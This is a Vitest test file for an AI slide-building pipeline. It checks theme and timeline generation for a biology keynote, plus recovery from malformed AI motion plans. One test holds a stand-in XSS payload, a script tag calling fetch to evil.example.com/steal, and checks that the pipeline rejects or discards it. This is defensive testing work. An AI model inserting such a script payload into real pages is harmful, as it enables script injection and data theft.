// @vitest-environment jsdom

import { describe, expect, it } from 'vitest';
import type { AgentOp } from '../../agent/ops-schema';
import { createPresentation, textFromString } from '../../schema';
import {
  evaluateTimelineAt,
  FakePlaybackClock,
  MotionRuntime,
  PresentationPlaybackController,
  runStudio4AgentPipeline,
  validatePresentationIRv4,
} from '../index';

describe('Phase 4 — End-to-End Agent R Studio 4.0 Pipeline & Security Validation', () => {
  it('runs the complete 10-stage Agent R -> Theme -> Motion -> Timeline -> Runtime pipeline cleanly offline', () => {
    const baseDoc = createPresentation('Cellular Respiration');
    const ops: AgentOp[] = [
      { op: 'apply_theme', theme: 'R1 Obsidian Keynote' },
      { op: 'create_slide', ref: 's1', name: 'Overview' },
      {
        op: 'add_element',
        slideRef: 's1',
        kind: 'heading',
        ref: 'el_title',
        x: 64,
        y: 64,
        w: 900,
        h: 96,
        props: {
          text: textFromString('Cellular ATP Synthesis'),
        },
      },
      {
        op: 'add_element',
        slideRef: 's1',
        kind: 'list',
        ref: 'el_points',
        x: 64,
        y: 190,
        w: 540,
        h: 220,
        props: {
          text: textFromString('Glycolysis in cytosol\nKrebs cycle in matrix\nElectron transport chain'),
        },
      },
      {
        op: 'add_element',
        slideRef: 's1',
        kind: 'bar-chart',
        ref: 'el_atp',
        x: 640,
        y: 190,
        w: 560,
        h: 320,
        props: {
          chartData: {
            labels: ['Glycolysis', 'Krebs', 'ETC'],
            series: [{ name: 'ATP Yield', values: [2, 2, 34] }],
          },
        },
      },
      {
        op: 'create_slide',
        ref: 's2',
        name: 'Summary',
      },
      {
        op: 'set_slide_source',
        slideRef: 's2',
        source: {
          html: '<section class="r1-scene"><h1>38 Total ATP per Glucose</h1></section>',
          css: '.r1-scene h1 { color: var(--r1-color-text); }',
          js: '',
        },
      },
    ];

    const runRes = runStudio4AgentPipeline({
      doc: baseDoc,
      ops,
      defaultSlideId: '',
      intent: 'Create an energetic 2-slide biology keynote with progressive reveals',
      requestedThemeName: 'R1 Obsidian Keynote',
    });

    expect(runRes.ok).toBe(true);
    if (!runRes.ok) return;

    const { v3Result, studio4 } = runRes;
    expect(v3Result.document.slides).toHaveLength(2);
    expect(v3Result.document.theme.name).toBe('R1 Obsidian Keynote');

    // Valid Studio 4.0 PresentationIRv4 with theme, tracks, fragments & transitions
    expect(validatePresentationIRv4(studio4.presentationV4).valid).toBe(true);
    expect(studio4.summary.themeId).toBe('theme-r1-obsidian-keynote');
    expect(studio4.summary.slideCount).toBe(2);
    expect(studio4.summary.trackCount).toBeGreaterThanOrEqual(3);
    expect(studio4.summary.fragmentCount).toBeGreaterThanOrEqual(2);
    expect(studio4.summary.validationPassed).toBe(true);

    // Explicit legacy downgrade warnings reported whenever v4 tracks exist (never silent)
    expect(studio4.legacyExportWarnings.length).toBeGreaterThan(0);

    // Single compiled PresentationTimeline plays smoothly via Phase 3 MotionRuntime & Controller
    const clock = new FakePlaybackClock(0);
    const runtime = new MotionRuntime();
    const controller = new PresentationPlaybackController({
      timeline: studio4.timeline,
      motionRuntime: runtime,
      clock,
      autoAdvanceSlides: true,
    });

    const elTitle = document.createElement('div');
    const elList = document.createElement('div');
    const titleId = studio4.presentationV4.slides[0].elements[0].id;
    const listId = studio4.presentationV4.slides[0].elements[1].id;
    controller.bindSlideTargets({
      resolveElement: (id) => (id === titleId ? elTitle : id === listId ? elList : null),
    });

    const midFrame = evaluateTimelineAt(studio4.timeline, 250);
    expect(midFrame.slideFrame).not.toBeNull();

    controller.play();
    clock.advanceBy(600, 20);
    expect(controller.getSnapshot().globalTimeMs).toBe(600);
    expect(controller.nextSlide()).toBe(true);
    expect(controller.getSnapshot().slideIndex).toBe(1);

    controller.dispose();
  });

  it('rejects script/network injections in AI motion output without executing code, and recovers safely when allowed', () => {
    const doc = createPresentation('Security Check');
    const ops: AgentOp[] = [
      { op: 'create_slide', ref: 's1', name: 'One' },
      {
        op: 'add_element',
        slideRef: 's1',
        kind: 'heading',
        ref: 't1',
        x: 64,
        y: 64,
        w: 600,
        h: 80,
        props: { text: textFromString('Security Gate') },
      },
    ];

    const hostileAiPlan = {
      planVersion: '4.0.0',
      reducedMotionRespect: true,
      slides: [
        {
          slideId: 'slide-x',
          fragments: [],
          animations: [
            {
              id: 'xss_attempt',
              kind: 'entrance',
              targetIds: ['el-x'],
              preset: 'fade',
              mode: 'parallel',
              rationale: '<script>fetch("https://evil.example.com/steal")</script>',
            },
          ],
          tracks: [],
        },
      ],
    };

    // Strict retry mode returns actionable error feedback
    const strictFail = runStudio4AgentPipeline({
      doc,
      ops,
      defaultSlideId: '',
      aiMotionPlan: hostileAiPlan,
      allowMotionRecovery: false,
    });
    expect(strictFail.ok).toBe(false);
    if (!strictFail.ok) {
      expect(strictFail.stage).toBe('studio4-motion');
      expect(strictFail.validationFeedback).toContain('unsafe_script_or_network');
    }

    // Recovery mode discards hostile payload completely and supplies deterministic clean motion
    const recoveredRun = runStudio4AgentPipeline({
      doc,
      ops,
      defaultSlideId: '',
      aiMotionPlan: hostileAiPlan,
      allowMotionRecovery: true,
    });
    expect(recoveredRun.ok).toBe(true);
    if (!recoveredRun.ok) return;
    expect(recoveredRun.studio4.rejectedUnsafePayload).toBe(true);
    expect(recoveredRun.studio4.recoveryApplied).toBe(true);
    expect(validatePresentationIRv4(recoveredRun.studio4.presentationV4).valid).toBe(true);
  });

  it('recovers malformed or partially invalid AI motion plans cleanly and rejects invalid v3 ops cleanly', () => {
    const doc = createPresentation('Recovery Test');
    const ops: AgentOp[] = [
      { op: 'create_slide', ref: 's1', name: 'Only' },
      {
        op: 'add_element',
        slideRef: 's1',
        kind: 'heading',
        ref: 't1',
        x: 64,
        y: 64,
        w: 600,
        h: 80,
        props: { text: textFromString('Resilience') },
      },
    ];

    const recoverableBadPlan = {
      planVersion: '4.0.0',
      reducedMotionRespect: true,
      slides: [
        {
          slideId: 'slide-123-unknown',
          fragments: [],
          animations: [],
          tracks: [],
        },
      ],
    };

    const res = runStudio4AgentPipeline({
      doc,
      ops,
      defaultSlideId: '',
      aiMotionPlan: recoverableBadPlan,
      allowMotionRecovery: true,
    });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.studio4.recoveryApplied).toBe(true);

    // Invalid v3 op still aborts cleanly at v3-pipeline gate
    const badV3 = runStudio4AgentPipeline({
      doc,
      ops: [{ op: 'remove_element', slideId: 'missing-slide', elementIds: ['missing-el'] }],
      defaultSlideId: 'missing-slide',
    });
    expect(badV3.ok).toBe(false);
    if (!badV3.ok) {
      expect(badV3.stage).toBe('v3-pipeline');
    }
  });
});
